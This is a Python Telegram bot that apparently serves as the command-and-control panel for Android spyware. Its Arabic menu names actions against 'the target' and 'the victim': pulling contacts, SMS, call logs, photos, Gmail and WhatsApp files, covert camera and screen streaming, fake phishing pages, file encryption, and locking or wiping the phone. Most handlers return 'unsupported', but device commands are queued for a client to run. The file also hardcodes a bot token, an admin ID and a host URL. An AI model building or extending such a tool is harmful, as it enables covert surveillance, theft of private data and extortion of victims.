
import json
import os
import subprocess
import time
from datetime import datetime
import telebot
from telebot import types

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DATA_FILE = os.path.join(BASE_DIR, "data.json")
DEVICES_FILE = os.path.join(BASE_DIR, "devices.json")
COMMANDS_QUEUE_FILE = os.path.join(BASE_DIR, "commands_queue.json")

DEFAULT_TOKEN = "8283787648:AAEuv9bAYzN4fW_KCUYqpqZJ_yrBwHZ7Nvw"
DEFAULT_ADMIN_ID = 7495054979
DEFAULT_HOST = "https://hasan-bot-dkw8.onrender.com"

file_data = {}
if os.path.isfile(DATA_FILE):
    try:
        with open(DATA_FILE, "r", encoding="utf-8") as f:
            file_data = json.load(f)
    except Exception:
        file_data = {}

API_TOKEN = (
    os.getenv("TELEGRAM_BOT_TOKEN")
    or file_data.get("token")
    or DEFAULT_TOKEN
).strip()

ADMIN_ID_RAW = str(
    os.getenv("TELEGRAM_ADMIN_ID")
    or file_data.get("id")
    or (file_data.get("admin_ids")[0] if isinstance(file_data.get("admin_ids"), list) and file_data.get("admin_ids") else DEFAULT_ADMIN_ID)
).strip()

ADMIN_ID = int(ADMIN_ID_RAW) if ADMIN_ID_RAW.isdigit() else DEFAULT_ADMIN_ID
HOST_URL = (os.getenv("HOST_URL") or file_data.get("host") or DEFAULT_HOST).strip()

bot = telebot.TeleBot(API_TOKEN)
OUT_DIR = os.path.join(BASE_DIR, "real_exports")
os.makedirs(OUT_DIR, exist_ok=True)

awaiting_toast = set()
photo_pull_paused = False
selected_device_id = None

UNSUPPORTED_MSG = "هذا الخيار غير متاح في بيئة الخادم الحالية."


def load_devices():
    if os.path.isfile(DEVICES_FILE):
        try:
            with open(DEVICES_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                if isinstance(data, list):
                    return data
        except Exception:
            pass
    return []


def save_devices(devices):
    try:
        with open(DEVICES_FILE, "w", encoding="utf-8") as f:
            json.dump(devices, f, ensure_ascii=False, indent=2)
    except Exception:
        pass


def get_device_by_id(dev_id):
    for d in load_devices():
        if str(d.get("id")) == str(dev_id):
            return d
    return None


def queue_command(dev_id, action, extra=None):
    queue = {}
    if os.path.isfile(COMMANDS_QUEUE_FILE):
        try:
            with open(COMMANDS_QUEUE_FILE, "r", encoding="utf-8") as f:
                raw = json.load(f)
                if isinstance(raw, dict):
                    queue = raw
        except Exception:
            queue = {}
    item = {
        "action": action,
        "time": datetime.now().isoformat(),
    }
    if extra is not None:
        item["extra"] = extra
    queue.setdefault(str(dev_id), []).append(item)
    with open(COMMANDS_QUEUE_FILE, "w", encoding="utf-8") as f:
        json.dump(queue, f, ensure_ascii=False, indent=2)


def is_owner(message):
    return bool(message.from_user and message.from_user.id == ADMIN_ID)


def run_cmd(cmd, timeout=30):
    try:
        p = subprocess.run(
            cmd,
            shell=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            timeout=timeout,
        )
        return p.returncode, (p.stdout or "").strip(), (p.stderr or "").strip()
    except subprocess.TimeoutExpired:
        return 124, "", "انتهت مهلة التنفيذ"
    except Exception as e:
        return 1, "", str(e)


def sh(cmd, timeout=30):
    _, out, _ = run_cmd(cmd, timeout=timeout)
    return out


def get_connected_devices_text():
    devices = load_devices()
    if not devices:
        return "لا توجد أجهزة متصلة مسجلة حالياً."
    lines = ["=== الأجهزة المتصلة ==="]
    for idx, d in enumerate(devices, start=1):
        name = d.get("name", "جهاز غير مسمى")
        dev_id = d.get("id", "unknown")
        status = d.get("status", "متصل")
        mark = " (المحدد حالياً)" if str(dev_id) == str(selected_device_id) else ""
        lines.append(f"{idx}. {name} [{dev_id}] - {status}{mark}")
    return "\n".join(lines)


def build_devices_inline_kb():
    devices = load_devices()
    kb = types.InlineKeyboardMarkup(row_width=1)
    if not devices:
        kb.add(types.InlineKeyboardButton("تحديث القائمة", callback_data="dev_refresh"))
        return kb
    for d in devices:
        dev_id = str(d.get("id", ""))
        name = d.get("name", "جهاز")
        prefix = "✅ " if dev_id == str(selected_device_id) else "📱 "
        kb.add(
            types.InlineKeyboardButton(
                f"{prefix}{name} ({dev_id})",
                callback_data=f"dev_select:{dev_id}",
            )
        )
    if selected_device_id:
        kb.add(
            types.InlineKeyboardButton(
                "🎛️ لوحة تحكم الجهاز المحدد",
                callback_data=f"dev_panel:{selected_device_id}",
            )
        )
    kb.add(types.InlineKeyboardButton("🔄 تحديث الأجهزة", callback_data="dev_refresh"))
    return kb


def build_device_control_inline_kb(dev_id):
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        types.InlineKeyboardButton("معلومات الجهاز", callback_data=f"cmd:{dev_id}:info"),
        types.InlineKeyboardButton("حالة الاتصال", callback_data=f"cmd:{dev_id}:ping"),
    )
    kb.add(
        types.InlineKeyboardButton("سحب جهات اتصال", callback_data=f"cmd:{dev_id}:contacts"),
        types.InlineKeyboardButton("سحب الرسائل", callback_data=f"cmd:{dev_id}:sms"),
    )
    kb.add(
        types.InlineKeyboardButton("سجل المكالمات", callback_data=f"cmd:{dev_id}:calls"),
        types.InlineKeyboardButton("سحب الصور", callback_data=f"cmd:{dev_id}:photos"),
    )
    kb.add(
        types.InlineKeyboardButton("⬅️ قائمة الأجهزة", callback_data="dev_refresh"),
    )
    return kb


def get_shared_dir():
    for p in [BASE_DIR]:
        if os.path.isdir(p):
            return p
    return ""


def send_txt(chat_id, prefix, title, body):
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    path = os.path.join(OUT_DIR, f"{prefix}_{ts}.txt")
    content = body.strip() if body and body.strip() else "لا توجد بيانات."
    with open(path, "w", encoding="utf-8") as f:
        f.write(content)
    try:
        with open(path, "rb") as doc:
            bot.send_document(chat_id, doc, caption=title)
    finally:
        if os.path.exists(path):
            os.remove(path)


def capture_photo(chat_id, cam_id, caption):
    bot.send_message(chat_id, UNSUPPORTED_MSG)


def send_photos(chat_id, limit=15):
    bot.send_message(chat_id, UNSUPPORTED_MSG)


def menu_kb():
    kb = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    buttons = [
        "سحب جهات اتصال",
        "سحب الرسائل",
        "سجل المكالمات",
        "إدارة الرسائل",
        "التطبيقات",
        "كاميرا أمامية",
        "كاميرا خلفيه",
        "الكاميرا الاماميه والخلفية",
        "سجل الحافظه",
        "تسجيل صوت",
        "اضهار رساله اسفل الشاشة",
        "لقطة شاشة",
        "ارسال رساله لجميع ارقام الهدف",
        "سحب رسايل جيميل",
        "اشعار صفحة مزورة",
        "اتصال من هاتف الهدف",
        "تشفير الملفات",
        "إلغاء قفل الجهاز",
        "قفل هاتف الهدف",
        "فرمته هاتف الهدف",
        "إيقاف البث المباشر",
        "بث مباشر للشاشة",
        "بث صامت للشاشة",
        "ايقاف كل الكاميرات",
        "إيقاف مراقبة الواتساب",
        "بدء مراقبة الواتساب",
        "ايقاف الصوت",
        "تشغيل الصوت",
        "ايقاف الاشعارات",
        "اضهار اشعارات الهدف",
        "سحب جميع الصور",
        "عرض جميع الملفات",
        "استئناف سحب الصور",
        "إيقاف سحب الصور",
        "الذاكرة الخارجية",
        "ملفات PDF",
        "Word ملفات",
        "جميع المستندات",
        "WhatsApp ملفات",
        "فرمت جهاز الضحية",
        "الأجهزة المتصلة",
    ]
    for i in range(0, len(buttons), 2):
        if i + 1 < len(buttons):
            kb.add(buttons[i], buttons[i + 1])
        else:
            kb.add(buttons[i])
    return kb


@bot.message_handler(commands=["start"])
def cmd_start(m):
    if not is_owner(m):
        return
    awaiting_toast.discard(m.from_user.id)
    bot.reply_to(m, "القائمة:", reply_markup=menu_kb())


@bot.callback_query_handler(func=lambda call: True)
def on_callback(call):
    global selected_device_id
    if not call.from_user or call.from_user.id != ADMIN_ID:
        return

    data = call.data or ""
    if data == "dev_refresh":
        bot.edit_message_text(
            get_connected_devices_text(),
            chat_id=call.message.chat.id,
            message_id=call.message.message_id,
            reply_markup=build_devices_inline_kb(),
        )
        bot.answer_callback_query(call.id, "تم التحديث")

    elif data.startswith("dev_select:"):
        dev_id = data.split(":", 1)[1]
        dev = get_device_by_id(dev_id)
        if not dev:
            bot.answer_callback_query(call.id, "الجهاز غير موجود")
            return
        selected_device_id = dev_id
        bot.edit_message_text(
            f"تم اختيار الجهاز: {dev.get('name', 'جهاز')} ({dev_id})",
            chat_id=call.message.chat.id,
            message_id=call.message.message_id,
            reply_markup=build_device_control_inline_kb(dev_id),
        )
        bot.answer_callback_query(call.id, "تم تحديد الجهاز")

    elif data.startswith("dev_panel:"):
        dev_id = data.split(":", 1)[1]
        dev = get_device_by_id(dev_id)
        name = dev.get("name", "جهاز") if dev else "جهاز"
        bot.edit_message_text(
            f"لوحة التحكم بالجهاز: {name} ({dev_id})",
            chat_id=call.message.chat.id,
            message_id=call.message.message_id,
            reply_markup=build_device_control_inline_kb(dev_id),
        )
        bot.answer_callback_query(call.id)

    elif data.startswith("cmd:"):
        parts = data.split(":", 2)
        dev_id = parts[1] if len(parts) > 1 else ""
        action = parts[2] if len(parts) > 2 else ""
        dev = get_device_by_id(dev_id)
        dev_name = dev.get("name", dev_id) if dev else dev_id
        queue_command(dev_id, action)
        bot.answer_callback_query(call.id, "تم إرسال الأمر إلى الطابور")
        bot.send_message(
            call.message.chat.id,
            f"✅ تم إرسال الأمر ({action}) إلى قائمة انتظار الجهاز: {dev_name} ({dev_id}).\nبانتظار جلب الأمر وتنفيذه من التطبيق.",
        )


@bot.message_handler(func=lambda m: True)
def on_msg(m):
    global photo_pull_paused
    if not is_owner(m):
        return
    uid = m.from_user.id
    txt = (m.text or "").strip()

    if uid in awaiting_toast:
        awaiting_toast.discard(uid)
        if selected_device_id:
            queue_command(selected_device_id, "toast", extra={"text": txt})
            bot.reply_to(
                m,
                f"✅ تم إرسال نص الرسالة إلى قائمة انتظار الجهاز ({selected_device_id}).",
                reply_markup=menu_kb(),
            )
        else:
            bot.reply_to(m, UNSUPPORTED_MSG, reply_markup=menu_kb())
        return

    if txt == "سحب جهات اتصال":
        send_txt(m.chat.id, "contacts", "سحب جهات اتصال", UNSUPPORTED_MSG)

    elif txt in ["سحب الرسائل", "إدارة الرسائل"]:
        send_txt(m.chat.id, "sms", txt, UNSUPPORTED_MSG)

    elif txt == "سجل المكالمات":
        send_txt(m.chat.id, "calls", "سجل المكالمات", UNSUPPORTED_MSG)

    elif txt == "التطبيقات":
        send_txt(m.chat.id, "apps", "التطبيقات", UNSUPPORTED_MSG)

    elif txt == "كاميرا أمامية":
        capture_photo(m.chat.id, 1, "كاميرا أمامية")

    elif txt == "كاميرا خلفيه":
        capture_photo(m.chat.id, 0, "كاميرا خلفيه")

    elif txt == "الكاميرا الاماميه والخلفية":
        capture_photo(m.chat.id, 0, "الكاميرا الخلفية")
        time.sleep(1)
        capture_photo(m.chat.id, 1, "الكاميرا الأمامية")

    elif txt == "ايقاف كل الكاميرات":
        bot.reply_to(m, UNSUPPORTED_MSG, reply_markup=menu_kb())

    elif txt == "سجل الحافظه":
        send_txt(m.chat.id, "clipboard", "سجل الحافظه", UNSUPPORTED_MSG)

    elif txt == "تسجيل صوت":
        bot.send_message(m.chat.id, "تعذر تسجيل الصوت في بيئة الخادم الحالية.")

    elif txt == "اضهار رساله اسفل الشاشة":
        awaiting_toast.add(uid)
        bot.reply_to(m, "أرسل النص:")

    elif txt == "لقطة شاشة":
        bot.send_message(m.chat.id, "تعذر التقاط لقطة شاشة في بيئة الخادم الحالية.")

    elif txt == "ايقاف الصوت":
        bot.reply_to(m, UNSUPPORTED_MSG, reply_markup=menu_kb())

    elif txt == "تشغيل الصوت":
        bot.reply_to(m, UNSUPPORTED_MSG, reply_markup=menu_kb())

    elif txt == "ايقاف الاشعارات":
        bot.reply_to(m, UNSUPPORTED_MSG, reply_markup=menu_kb())

    elif txt == "اضهار اشعارات الهدف":
        send_txt(m.chat.id, "notifications", "اضهار اشعارات الهدف", UNSUPPORTED_MSG)

    elif txt == "سحب جميع الصور":
        if photo_pull_paused:
            bot.reply_to(m, "سحب الصور متوقف مؤقتاً.", reply_markup=menu_kb())
        else:
            send_photos(m.chat.id, limit=15)

    elif txt == "استئناف سحب الصور":
        photo_pull_paused = False
        bot.reply_to(m, "تم.", reply_markup=menu_kb())

    elif txt == "إيقاف سحب الصور":
        photo_pull_paused = True
        bot.reply_to(m, "تم.", reply_markup=menu_kb())

    elif txt == "عرض جميع الملفات":
        send_txt(m.chat.id, "all_files", "عرض جميع الملفات", UNSUPPORTED_MSG)

    elif txt == "الذاكرة الخارجية":
        send_txt(m.chat.id, "ext_storage", "الذاكرة الخارجية", UNSUPPORTED_MSG)

    elif txt == "ملفات PDF":
        send_txt(m.chat.id, "pdf_files", "ملفات PDF", UNSUPPORTED_MSG)

    elif txt == "Word ملفات":
        send_txt(m.chat.id, "word_files", "Word ملفات", UNSUPPORTED_MSG)

    elif txt == "جميع المستندات":
        send_txt(m.chat.id, "all_docs", "جميع المستندات", UNSUPPORTED_MSG)

    elif txt == "WhatsApp ملفات":
        send_txt(m.chat.id, "wa_files", "WhatsApp ملفات", UNSUPPORTED_MSG)

    elif txt == "الأجهزة المتصلة":
        bot.reply_to(
            m,
            get_connected_devices_text(),
            reply_markup=build_devices_inline_kb(),
        )

    elif txt in [
        "ارسال رساله لجميع ارقام الهدف",
        "سحب رسايل جيميل",
        "اشعار صفحة مزورة",
        "اتصال من هاتف الهدف",
        "تشفير الملفات",
        "إلغاء قفل الجهاز",
        "قفل هاتف الهدف",
        "فرمته هاتف الهدف",
        "إيقاف البث المباشر",
        "بث مباشر للشاشة",
        "بث صامت للشاشة",
        "إيقاف مراقبة الواتساب",
        "بدء مراقبة الواتساب",
        "فرمت جهاز الضحية",
    ]:
        bot.reply_to(m, UNSUPPORTED_MSG, reply_markup=menu_kb())


if __name__ == "__main__":
    bot.infinity_polling(none_stop=True)
